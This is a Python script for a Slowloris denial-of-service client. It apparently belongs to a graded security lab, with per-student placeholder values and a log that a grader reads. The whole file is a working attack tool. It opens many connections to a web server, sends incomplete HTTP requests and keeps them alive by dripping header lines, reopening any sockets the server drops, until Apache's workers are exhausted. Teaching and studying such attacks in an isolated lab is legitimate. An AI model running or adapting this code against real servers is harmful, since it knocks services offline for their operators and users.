#!/usr/bin/env python3
"""Custom Slowloris low-and-slow HTTP DoS client.

Opens many TCP connections to the lab victim, sends an incomplete HTTP request
on each, and keeps every socket alive by dripping one extra header line at a
fixed interval -- never sending the blank line that would complete the request.
A prefork Apache server dedicates one worker per connection and runs out of
workers while bandwidth stays tiny.

Only contacts the lab victim address. Do not point this at any external host.

Attack intensity tokens below are replaced per student by parameter.config.
"""

from __future__ import print_function

import os
import random
import socket
import sys
import time

TARGET_HOST = "172.25.0.VICTIMHOST"
TARGET_PORT = LISTEN_PORT
LOG_TAG = LOGSTEM

# Individualized once by parameter.config (each token appears only here).
N_CONN = NUM_CONNECTIONS
DRIP_SEC = DRIP_INTERVAL
RAMP_SEC = RAMP_SECONDS

# Individualized name plus a stable copy the grader reads.
LOG_PATHS = (
    os.path.expanduser("~/slowloris.log"),
    os.path.expanduser("~/slowloris_%s.log" % LOG_TAG),
)


def log(msg):
    line = "%s SLOWLORIS %s" % (time.strftime("%Y-%m-%d %H:%M:%S"), msg)
    print(line, flush=True)
    for path in LOG_PATHS:
        with open(path, "a") as fh:
            fh.write(line + "\n")


def open_socket():
    """Open one connection and send a partial request (no terminating blank line)."""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(4)
    s.connect((TARGET_HOST, TARGET_PORT))
    # Incomplete request: headers without the final CRLFCRLF.
    payload = (
        b"GET /?%d HTTP/1.1\r\n" % random.randint(0, 2000)
        + b"Host: %s\r\n" % TARGET_HOST.encode()
        + b"User-Agent: Mozilla/5.0 (lab-slowloris)\r\n"
        + b"Accept-Language: en-US,en\r\n"
    )
    s.sendall(payload)
    return s, len(payload)


def main():
    log("start target=%s:%d connections=%d drip=%ds ramp=%ds"
        % (TARGET_HOST, TARGET_PORT, N_CONN, DRIP_SEC, RAMP_SEC))

    sockets = []
    bytes_sent = 0
    batch = max(1, N_CONN // 5)
    goal = 0
    while len(sockets) < N_CONN:
        goal = min(N_CONN, goal + batch)
        while len(sockets) < goal:
            try:
                s, n = open_socket()
                sockets.append(s)
                bytes_sent += n
            except socket.error:
                break
        log("ramp open=%d/%d bytes_sent=%d" % (len(sockets), N_CONN, bytes_sent))
        if len(sockets) >= N_CONN or len(sockets) < goal:
            break
        if RAMP_SEC:
            time.sleep(RAMP_SEC)
    log("opened %d sockets bytes_sent=%d" % (len(sockets), bytes_sent))

    while True:
        log("keep-alive drip on %d sockets bytes_sent=%d"
            % (len(sockets), bytes_sent))
        for s in list(sockets):
            try:
                drip = b"X-a: %d\r\n" % random.randint(1, 5000)
                s.sendall(drip)
                bytes_sent += len(drip)
            except socket.error:
                sockets.remove(s)
                try:
                    s.close()
                except Exception:
                    pass
        # Re-open sockets the server reclaimed to sustain pressure.
        while len(sockets) < N_CONN:
            try:
                s, n = open_socket()
                sockets.append(s)
                bytes_sent += n
            except socket.error:
                break
        time.sleep(DRIP_SEC)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        log("stopped")
        sys.exit(0)
